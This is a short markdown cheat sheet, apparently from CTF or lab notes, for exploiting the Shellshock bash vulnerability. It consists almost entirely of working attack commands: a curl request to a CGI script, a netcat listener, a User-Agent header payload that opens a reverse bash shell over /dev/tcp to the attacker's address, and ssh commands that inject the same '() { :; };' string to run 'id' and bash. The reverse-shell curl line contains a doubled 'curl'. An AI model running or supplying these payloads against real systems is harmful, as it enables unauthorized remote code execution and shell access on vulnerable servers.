# target
curl -v http://ip-address/cgi-bin/test/test.cgi

# shell-1
```
nc -lvp 4747
```

# shell-2
```
curl -H 'User-Agent: () { :; }; /bin/bash -i > & /dev/tcp/your-ip-address/4747 0>&1' curl -v http://ip-address/cgi-bin/test/test.cgi
```

***
# ssh reverse shell
```
ssh -i noob root@ip -t '() { :; }; id'
ssh -i noob root@ip -t '() { :; }; /bin/bash'
```
